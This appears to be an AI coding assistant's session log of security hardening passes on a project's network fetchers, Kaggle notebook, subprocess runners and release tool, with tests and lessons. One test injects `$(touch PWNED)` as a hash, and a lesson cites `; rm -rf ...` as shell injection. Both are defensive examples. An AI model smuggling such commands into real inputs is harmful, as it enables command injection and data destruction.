- Tests: 16 new notebook tests run the real cells alone with a stand-in venv Python, git and cmake that act like the project's tools (refusing to overwrite); 7 new reader tests. **33 fail on 0.5.216** (14 notebook, 19 reader; 6 of the reader ones only because the expected version is now v8). Deliberate breaks of the fix: the first try caught 12 of 15; I added tests for the three gaps (a clone that leaves no commit, an old `llama_built_with` in saved results, a clearer message when no toolkit is named). Now **15 of 15 caught**. Full suite: 5280 passed, 17 skipped (one test needed my temporary venv in a folder the `nobody` account can read; it passes there).
- Not shown: stand-in tools only. No GPU here; nothing about the T4 or the RX 470s. The next real Kaggle run is still the proof.

### What you learned
1. **"Never overwrite" plus "read it afterwards" can lie.** Refusing to overwrite is a good safety rule, but if the code then reads the file anyway, it reads the *old* one. Whenever a step reuses a file name, delete the old file first, or check the tool actually succeeded.
2. **Leftovers are invisible inputs.** A notebook that worked on its first run can behave differently on its second, because the disk isn't empty any more. Good tests put yesterday's leftovers in place on purpose and check today's answer.
3. **Record what actually happened, not what was planned.** "We tried CUDA 12 first" isn't the same as "CUDA 12 built it". Writing a small note at the moment of success (which toolkit built it) is what lets a later reader check it.

## 2026-12-18: The site checker can't be stalled or crashed by a slow or odd website (0.5.218)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. So this pass audited the one tool that talks to websites the project doesn't control: `site_check live`, which the weekly workflow runs with `--outbound` since 0.5.215 (code audit hundred-and-twenty-second pass).
- Found, each shown with a real server on this machine on 0.5.217:
  1. **The 15 s timeout wasn't a time limit for the answer.** urllib's `timeout` applies to each single read. A server sending its headers one byte every 0.5 s held a request with `timeout=2` for 18.5 s; with the real 15 s and 2 MB cap, hours. The workflow had no `timeout-minutes`, so GitHub would let it run 6 hours. Any of the 8 linked sites (or your own site, during an outage) could do this.
  2. **One odd answer crashed the whole run.** A reply that isn't HTTP, has 101 headers or a 70,000-byte header line raises `http.client` errors nothing caught: traceback, no report, and you'd not learn about the other sites.
  3. **A cut-short answer looked normal.** A body that stopped at 12 of its stated 40 bytes came back as a plain 200.
- Fixed (`fetch-deadline-v1`): a timer shuts the connection after 30 s from connecting to the last byte (plain and TLS, handshake included); odd answers are one line (a note for a linked site, a failure for the site itself); a 2xx cut short is refused; error pages' bodies are never read (only their status matters); the outbound pass stops after 600 s and lists what it skipped; the workflow stops at 30 minutes. Still standard library only, since the workflow installs nothing (a test checks).
- Tests: 19 in `tests/test_fetch_deadline.py`, with real sockets and a TLS certificate made in the test. **16 fail on 0.5.217** (the drip tests never return there at all; a first run against the old code was still stuck after 10 minutes). Deliberate breaks of the fix: the first try caught 14 of 15; the miss (a connection that finishes after the deadline already passed) got its own test, now **15 of 15**. Full suite: 5299 passed, 17 skipped (the one `nobody` test needs the venv in a folder that account can read; it passes there).
- Not shown: nothing was run against the real sites (this sandbox can't reach them). DNS lookups still follow the system's limits. Homepage and its copy unchanged.

### What you learned
1. **A "timeout" often means "time between bytes", not "total time".** Many network libraries work this way. A server that sends a little, often enough, never trips it. If you need a real limit, you set a clock for the whole thing yourself.
2. **Code that reads other people's servers must expect nonsense.** Not just "no answer" but answers that aren't proper HTTP at all. The rule from earlier audits applies here too: anything from outside gets turned into one plain line, never a crash that hides everything else.
3. **Put a ceiling on the whole job, too.** Even with every request limited, a backstop (`timeout-minutes: 30`) means that if something unexpected still hangs, you find out in half an hour, not after six hours of nothing.

## 2026-12-18: A results block damaged while copying still gets read, or says exactly where (0.5.219)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. So this pass audited the step right after your Kaggle run: **you copying the results block back** (code audit hundred-and-twenty-third pass).
- Found, by feeding 0.5.218's reader 11 realistic kinds of copy damage: Windows line endings, tabs and trailing spaces were fine, but **5 were refused with no way forward**: leading spaces turned into non-breaking spaces (common when copying out of a web page on a phone), curly quotes (notes and chat apps), a zero-width character, an email reply's `> ` on every line, and a file saved as UTF-16 (what Windows PowerShell's `>` writes). Each gave `Can't read it: results block is not plain JSON (Expecting value)`, with no line and no hint. You'd have been stuck after a 25-minute run.
- The key fact: the notebook prints the block with `json.dumps`, which writes **plain ASCII only** (anything else becomes `\u...` text). So any other character in the block got there while copying. A test now checks the notebook keeps it that way.
- Fixed (`paste-repair-v1`, reader `kaggle-results-v3`): damage that maps back to exactly one ASCII character is undone before the JSON is read and counted at the top of the report: unusual spaces, invisible characters, curly double and single quotes, Unicode line breaks, the `> ` quoting (only when every line has it; a real JSON line never starts with `>`), and UTF-16 with its byte-order mark. Anything else (an em dash where `--` was, `...` as one character, French quotes with the spaces they add, an accented letter) **can't be traced back to one character**, so it's refused with its line, column and character name. A value split over two lines (a chat app wrapping long lines) is refused as that. Both point you to `results-summary.json` in Kaggle's Output panel, which never goes through a clipboard. Text you add above or below the `=====` lines is still ignored.
- What it looks like:

```
Fixed copy damage before reading (the notebook prints plain ASCII, so each maps back to one character): 342 non-breaking or other unusual spaces, 114 curly double quotes, 45 email quote marks (>) at line starts

Can't read it: line 12, column 21 of the JSON (counting from the line after 'copy from here') has U+2014 EM DASH; the notebook prints plain ASCII, so it was changed while copying and can't be undone safely. Copy the block again straight from Kaggle, or download results-summary.json from the notebook's Output panel and read that file instead
```

- Repairs can't flatter a run: they happen while reading, before any step is judged. One test damages a CPU-fallback block every way at once and checks it's still judged exactly like the clean copy (`device_check` a problem, "used the GPU" unticked).
- Tests: 37 in `tests/test_kaggle_paste.py`; **33 fail on 0.5.218**. 16 deliberate breaks of the fix (drop one repair, strip `>` from only some lines, accept French quotes, skip the ASCII check, report the wrong column, ...): **16 of 16 caught**. One test expectation of mine was wrong at first (I miscounted the indented lines in a nested JSON file); the code was right, the test now counts them from the file itself.
- Not shown: no real v8 block exists yet; the damage is simulated in the shapes phones, chat apps, email and PowerShell produce. Nothing here touches the notebook, the T4 or the RX 470s. Homepage unchanged.

### What you learned
1. **Know what "clean" looks like, then anything else is evidence.** Because the notebook only ever prints plain ASCII, a curly quote in the block can't be the notebook's; it must be the copy. Having that one firm rule is what makes it safe to fix some damage automatically.
2. **Only undo what can be undone exactly.** A curly quote always came from a straight one, so putting it back is exact. An em dash could have come from `--` or `---`, so guessing would be making data up. Fix the first kind, refuse the second, and say where.
3. **An error message is a set of directions.** "Not plain JSON" leaves you stuck; "line 12, column 21 has an em dash; copy again or use the Output panel file" tells you what happened and what to do next. The safest path (a file that never touches a clipboard) is named every time.

## 2026-12-18: The weekly vulnerability check can't be stalled, crashed or fooled by PyPI's answer (0.5.220)

- Checked first: PR #11 (drafts into main) is green (tests, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. Last pass (0.5.218) made the site checker safe against slow and odd websites; this pass asked the same questions of the *other* tool that talks to the internet unattended every Monday: `vuln_check`, which asks PyPI about each locked package (code audit hundred-and-twenty-fourth pass).
- Found, each shown on 0.5.219 with a real local server standing in for PyPI:
  1. **The 20 s timeout wasn't a time limit.** Headers sent one byte every 0.25 s were accepted after **86 s**. httpx's timeout, like urllib's, counts each single read. The `vuln-check` workflow had no time limit, so GitHub's 6 hours applied.
  2. **No size limit, and compression was asked for.** A 298 KB gzip answer was unpacked to 300 MB and parsed; memory went from 620 MB to 1.4 GB.
  3. **Two crashes.** An answer nested 100,000 brackets deep (RecursionError) and a record with `"aliases": 5` (TypeError) ended the run with a traceback: no report, no other package checked.
  4. **Two false passes.** `"vulnerabilities"` written twice (a real problem first, an empty list second) passed as "no known problems", because Python keeps the last copy; a record with no `id` was silently skipped, so it passed too.
  5. A redirect to another site was followed (that site was asked) before being refused.
- Fixed (`pypi-fetch-v1`): the fetcher now uses the site checker's watchdog (30 s for the whole answer, connect to last byte), asks for no compression and refuses it, reads at most 8 MiB (biggest real answer I found: 1.2 MB; this lock's: 145 KB), follows at most 3 redirects and only on `https://pypi.org`, reads JSON with the project's strict reader (no key twice, no NaN, 32 levels), and checks every record's shape before using it. Anything off is **"couldn't check it", which fails**, never passes. All lookups together get 600 s; the workflow stops at 20 minutes. Record grouping went from comparing every pair to linear time (5,000 records took over 2 s before).
- Real run against PyPI from here: **32 of 32 packages checked in 2.0 s, no known problems.**
- Tests: 37 in `tests/test_pypi_fetch.py` (real sockets on 127.0.0.1, including the drip, gzip, size, not-HTTP, cut-short, deep, NaN, duplicate-key and redirect cases), plus the 8 fetcher tests in `tests/test_vuln_check.py` rewritten for the new interface. One test compares the new grouping against the old one on 200 random sets of records. 22 deliberate breaks of the fix (drop the size check, follow any redirect, skip the record check, forget the budget, ...): **22 of 22 caught**. Honest note: most new tests can't even run on 0.5.219 because the fetcher's interface changed (it took an httpx client), so the proof of the old behaviour is the reproduction above, not a "fails on old code" count. My first full run caught one slip of my own: `fetch_url`'s new `max_body` default was fixed when the module loaded, so an existing test that lowers `MAX_BODY` stopped working; it now reads `MAX_BODY` at call time. Full suite after: **5374 passed, 16 skipped**.
- Not shown: nothing was faked on the real PyPI. DNS lookups still follow the system's limits. Homepage and its copy unchanged.

### What you learned
1. **Fix a pattern everywhere, not just where you found it.** Last session found "timeout means time between bytes" in the site checker. The same mistake was sitting in the vulnerability checker, with a different library. When you find a bug class, list every place that does the same job.
2. **For a safety check, "couldn't read it" must count as a fail.** A checker that skips what it can't understand will report "all clear" exactly when something odd is going on. Odd answers here now turn the check red, with one plain line saying why.
3. **Duplicate keys in JSON are a quiet trap.** `{"a": 1, "a": 2}` is accepted by most readers, and different readers keep different copies. A reviewer can see the first while the program uses the second. Refusing duplicates removes the ambiguity.

## 2026-12-18: The worker can't be held for hours by a reply that never finishes its headers (0.5.221)

- Checked first: PR #11 (drafts into main) is green (tests, vulns, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. Last session's lesson was "fix a pattern everywhere", so this pass listed **every** place the project waits for a web reply and checked each for the "timeout means time between bytes" mistake fixed in the site checker (0.5.218) and the vulnerability check (0.5.220) (code audit hundred-and-twenty-fifth pass).
- Found three, all using httpx:
  1. **The worker** (`worker_guard.request_json`). Its notes and the README said "the whole reply must arrive within 60 s", but the clock was only looked at while reading the *body*. Waiting for the *headers* had no deadline. Shown on 0.5.220 with a real local server: headers sent one byte every 0.2 s held a request with a 1 s deadline for **8 s**, until the test server gave up. At the worker's real settings (10 s per read, 60 s deadline) one header byte every 9 s could hold a worker for about **40 hours**, taking no jobs and printing nothing. A coordinator, a stuck proxy, or anyone in the middle of the connection could do it.
  2. **The operator tools** (`challenge_pool`, `submit`, `rehearsal`) use the same reader: same gap.
  3. **The model download** had the header gap and a second one: it only checked its clock after each whole 1 MiB block, so a body dripping one byte every 59 s slipped past its one-hour deadline too.
- Fixed (`reply-deadline-v1`, new `app/http_deadline.py`): instead of checking the clock *between* reads, the limit now sits *inside* httpx's network layer. Every connect, TLS handshake, read and write is told "wait at most the time left". That also covers connections httpx keeps open and reuses, and proxy connections from the environment. The worker, the operator client and the model download each set the deadline around their requests. Messages stay plain: `no reply from the coordinator within 60 s` (the worker backs off and asks again, like any unreachable coordinator); a body that's too slow is still `reply too slow (over 60 s)` and stops the worker, exactly as before; the download says `download took longer than N seconds; stopped` and leaves nothing behind. If a future httpx release is built differently, the worker stops with one line instead of quietly running without the deadline.
- Before/after on the same reproduction: headers drip **8.0 s → 1.0 s**; body drip 1.0 s (already limited) → 1.0 s.
- Tests: 26 in `tests/test_reply_deadline.py`, all real sockets on 127.0.0.1 (plain and TLS with a certificate made in the test). **10 fail or hang on 0.5.220** (each run alone with a 25 s cap; the drip tests never return there). The ones that pass on old code are expected: the body drip (already limited), honest replies, and the deadline helper's own rules. Deliberate breaks of the fix: my first try caught 13 of 14; the miss was "connect not limited", because connecting to a local test server is instant. I found that a listener with a full queue makes connecting just wait, added that test, and the full set is now **22 of 22 caught**. Related suites (worker guard, model fetch): 230 passed. Full suite: **5399 passed, 17 skipped** (16 before; the extra skip varies with the machine, all 26 new tests pass when run on their own).
- Not shown: nothing here touches a GPU, the T4 or the RX 470s. DNS lookups still follow the system's own limits. Homepage and its copy unchanged.

### What you learned
1. **A promise in the docs is a test you haven't written yet.** The README said "the whole reply must arrive within 60 s". Nobody had tested the *start* of the reply, only the middle. Turning each sentence of a promise into a test is how this gap showed up.
2. **Where you put a limit matters.** Checking the clock *between* pieces only works if pieces keep arriving. Putting the limit *inside* the wait ("you may wait at most 0.7 s more") means even a reply that sends nothing, or one byte at a time, gets stopped on time.
3. **When a test can't fail, find a way to make it fail.** "Connecting never finishes" seemed impossible to test locally, so the first round of deliberate breaks missed it. A full listen queue makes a real, local connect hang, so now that break is caught too.

## 2026-12-18: The Kaggle notebook's time limits really stop things (0.5.222)

- Checked first: PR #11 (drafts into main) is green (tests, vulnerability check, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. The last two passes found "a timeout that isn't really a time limit" in the site checker and the vulnerability check, so this pass (code audit hundred-and-twenty-sixth) looked for the same class in the one thing you'll run next: the Kaggle notebook.
- Found on notebook v8, each shown by running its real cells here:
  1. **A timed-out step stopped only the shell.** `sh()` used `subprocess.run(shell=True, timeout=...)`; Python then kills the shell and nothing else. The other side of `pytest | tail`, the commands after `&&` (`git init && git fetch`), make's compilers under `cmake --build` and anything in the background kept running. On Kaggle that means a hung build keeps the CPUs busy through the next cells, or an orphaned llama-cli keeps the card while llama-bench measures it. What the step had printed so far was thrown away.
  2. **One odd byte failed a step.** A command printing a byte that isn't UTF-8 raised `UnicodeDecodeError`.
  3. **No limit at all on nvidia-smi and nvcc** in the build cell (three nvidia-smi calls). nvidia-smi is known to hang on a stuck driver; Run All would wait until Kaggle's session limit, using your weekly GPU hours. No card gave `IndexError: list index out of range`.
  4. **Web answers had only per-read timeouts** (the internet check and Hugging Face's file list), the same mistake as 0.5.218 and 0.5.220. And the file list's sha256 went **straight into a shell command**, with no size limit and no shape check (a missing file was a bare `StopIteration`).
- Fixed (notebook v9, `kaggle-timeouts-v1`; reader `kaggle-results-v4` expects v9): every program runs in its own process group, and at its time limit (or when you press Stop) the whole group is stopped, with a 5 s grace so even a process that left the group can't hold the cell. The step reads `FAILED: TimeoutError: stopped after N s, its time limit, with everything it started: ...`, its output so far is shown, and Run All carries on. Output is decoded with replacement characters. nvidia-smi and nvcc get 60 s each; no card says "Settings > Accelerator > GPU T4 x2". A new `get()` needs the whole web answer within 30 s (GitHub) or 60 s (Hugging Face); the list is read up to 2 MB, type-checked, the file must appear exactly once, and its sha256 is used only as exactly 64 lowercase hex characters.
- Tests: 32 in `tests/test_kaggle_timeouts.py` (real process groups checked through `/proc`, a stand-in urlopen that drips one byte at a time, a hung stand-in nvidia-smi, `$(touch PWNED)` as the hash). **27 fail on v8**; the 5 that pass guard what must stay the same (a normal command's output and return code, two cards, the normal model list, a refused request, no internet). 18 deliberate breaks of the fix: the first try caught 16; I added tests for the two gaps (a fetch error swallowed, the driver-version nvidia-smi call unbounded), now **18 of 18**. My own slip on the way: the first non-UTF-8 test passed on v8 because Python turned my `\377` into a real character before the shell saw it; with a raw string it fails on v8 as it should. Full suite, after rebasing onto 0.5.221 (another session's reply-deadline pass landed on the drafts branch while this one ran, so this became 0.5.222 and the hundred-and-twenty-sixth pass): **5432 passed, 16 skipped**, from a venv the `nobody` account can read.
- Not shown: stand-in programs only, no GPU here. Nothing new about the T4 or the RX 470s; the next real Kaggle run is still the proof. Homepage and its copy unchanged.

### What you learned
1. **Stopping a program doesn't stop the programs it started.** A shell running `a | b` or `a && b` starts children; killing the shell leaves them running. Putting the command in its own *process group* and stopping the group is how you stop all of it at once.
2. **Every outside program needs a limit, even "quick" ones.** `nvidia-smi --version`-style checks usually take a second, so nobody gives them a timeout. The day the driver is stuck, that one-second call is the thing that hangs the whole run.
3. **Text from the internet must never be pasted into a shell command unchecked.** If a "hash" can be anything, it can be `; rm -rf ...`. Checking that it is exactly what a hash looks like (64 hex characters) makes it safe to use.

## 2026-12-18: The rig inventory can't be crashed, flooded or held by the programs it runs (0.5.223)

- Checked first: PR #11 (drafts into main) is green (tests, vulnerability check, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. Last pass fixed "a time limit that stops only the shell" in the Kaggle notebook, so this pass (code audit hundred-and-twenty-seventh) listed every place the project's own code starts a program. llama-cli in the worker, `gpu_run` and the GPU-or-CPU device check were already safe (own process group, capped output). One wasn't: `hw_inventory.run_command`, which runs `lspci`, `vulkaninfo` and `uname` for **the rig inventory (the first thing you'll run on the RX 470 rig)** and for **the volunteer probe** linked from /contribute.
- Found, each shown on 0.5.222 with honest-but-odd stand-in programs:
  1. **One odd byte crashed it.** A device or driver name containing a byte that isn't UTF-8 gave `UnicodeDecodeError`: no inventory at all.
  2. **A timeout stopped only the program.** Anything it started kept running, and everything it had printed was thrown away (2 sleepers left behind in the test).
  3. **A finished program read as timed out** when a background child still held its output: 20 s wait, output lost, child left running.
  4. **All output held in memory, then cut.** 400 MB printed took the tool to **1.1 GB** to keep 20,000 characters.
  5. **The cut kept the end of `lspci -nnk`.** The cards are listed first (`01:00.0`), so on a board with roughly 90+ PCI devices the inventory would say "lspci sees no AMD graphics card": wrong Phase 3 evidence, silently.
  6. Smaller: the program could read your terminal (stdin open), and one stuck in the kernel after being killed (a hung GPU driver can do that) would hold the tool forever.
- Fixed (`rig-commands-v1`): own process group, stdin closed, each output stream read as it arrives up to 1 MiB, the whole group stopped when the program ends or hits its limit, every wait after that capped at 5 s, odd bytes shown as `�`, and the whole stdout parsed (the saved report keeps the first 20,000 characters and adds a finding saying so). A command that didn't finish cleanly has no exit code, so it can never count as working, and its finding now reads `` `vulkaninfo --summary` didn't finish: stopped after 20 s, its time limit, with everything it started `` instead of `failed (exit None, TimeoutExpired)`.
- Tests: 18 in `tests/test_rig_commands.py`, checking through `/proc` that nothing a stand-in started is left running. **16 fail on 0.5.222** (honest note: 6 of those fail because they lower the new limits, which don't exist on the old code; the flood itself was shown by the reproduction above). 20 deliberate breaks of the fix: first round **19 of 20**; the miss was "stdin left open", because pytest's own stdin is empty so the stand-in had nothing to read. The test now puts typed text on stdin first: **20 of 20 caught**. My own slip on the way: the "process that leaves its group" test passed by luck at first, because the cleanup killed the stand-in before it had left; it now waits half a second so it really escapes. Full suite: **5449 passed, 17 skipped**.
- Not shown: nothing ran on a GPU or the real rig; `lspci` and `vulkaninfo` aren't even installed here, so all stand-ins. `release make`'s git calls still use plain `subprocess.run` (they only ask git things that start nothing). Homepage and its copy unchanged.

### What you learned
1. **Look for the same bug in your own code, not just the notebook.** Last pass found "the time limit only stops the shell" in Kaggle cells. Listing every place the project starts a program found one more with the same weakness, plus four others nearby.
2. **Cutting output to size can delete the important part.** Keeping "the last 20,000 characters" sounds harmless, but `lspci` lists graphics cards *first*. Decide which end matters before you trim, and read everything before you trim the saved copy.
3. **"Kill" doesn't always work, so every wait needs a limit.** A program stuck inside a driver ignores even the strongest kill signal. A tool that waits for it with no time limit hangs with it; one that waits 5 s, says what happened and moves on doesn't.

## 2026-12-19: `release make` can't be crashed or held by git, and says what really went wrong (0.5.224)

- Checked first: PR #11 (drafts into main) is green (tests, vulnerability check, Netlify preview), no conflicts, and `main` is already inside the drafts branch. Phases 2, 4, 5 and worker keys are done; what's left on the list needs the RX 470 rig, your Kaggle run, or your decision. Last session ended by naming the one place left where the project's own code starts a program the old way: the `git` calls in `python -m app.release make`, the step a release signer runs before signing (code audit hundred-and-twenty-eighth pass).
- Found, each shown on 0.5.223 with the real git and stand-ins:
  1. **A hung git ended `make` with a traceback** (`TimeoutExpired`) after 60 s, and only git itself was stopped; anything it had started kept running.
  2. **A committed file whose name isn't UTF-8 crashed `make`** (`UnicodeDecodeError`). That happens with files made on machines set to an older character set, e.g. `caf\xe9.txt`.
  3. **Every git failure read "is not inside a git checkout".** Also for a fresh `git init` with no commits yet, and for a checkout with a damaged object file. Wrong directions for the person signing.
  4. Smaller: git's output had no size limit, and the commit id it printed was only checked for length, not that it's hex.
- Fixed (`release-git-run-v1`): git now runs through the same safe runner as the rig tools (own process group, stdin closed, 64 MiB per output stream, 60 s per call, whole group stopped at the end). Each failure is one line: `this checkout has no commits yet; commit the files first`, `` `git ls-tree` failed ... (exit 128): fatal: ... `git fsck` checks it `` (git's own line, cut to 200 characters, with control characters replaced so a file name can't send escape codes to your terminal), `didn't finish: stopped after 60 s, its time limit, with everything it started`, or the file name to rename with `git mv`. The commit id must be exactly 40 hex characters before it goes back to git. The shared runner gained a per-call output limit; the rig tools keep their 1 MiB.
- Before/after on the same four cases: no commits "not inside a git checkout" → "no commits yet"; bad name traceback → one line naming it; damaged checkout "not inside a git checkout" → git's own error and `git fsck`; hung git 60 s + traceback → one line at the limit, nothing left running (checked through `/proc`).
- Tests: 16 in `tests/test_release_git_run.py`. **11 fail on 0.5.223** (honest note: 3 of those only because they set the new limits, which don't exist there; the hang itself was shown by the reproduction). The 5 that pass guard what must stay the same. 16 deliberate breaks of the fix: first round **15 of 16**; the miss was "stdin left open", exactly last session's lesson (pytest's own stdin is empty, so the stand-in had nothing to read). I'd written the test without typed input anyway; it now puts text on stdin first: **16 of 16 caught**. Two older tests in `test_release_git_env.py` spied on `subprocess.run`; git now starts through `Popen`, so they watch that instead (same checks: the three allowed environment variables, no replacements, nothing runs with loader code set).
- Full suite: **5465 passed, 17 skipped** (5449 before, plus the 16 new).
- Not shown: nothing here touches a GPU, the T4 or the RX 470s. Homepage and its copy unchanged.

### What you learned
1. **An error message that's wrong is worse than a crash.** "Not inside a git checkout" for a repo with no commits sends you checking folders when the fix is "make your first commit". Matching the message to what git actually said is a small change with a big effect on the person reading it.
2. **Text from a program can carry hidden commands for your terminal.** Escape codes in a file name can retitle or recolour a terminal. Replacing control characters before printing someone else's text is a cheap habit.
3. **Write down the next step when you stop.** Last session's notes said exactly which call was left. That made this session's target obvious instead of a search.
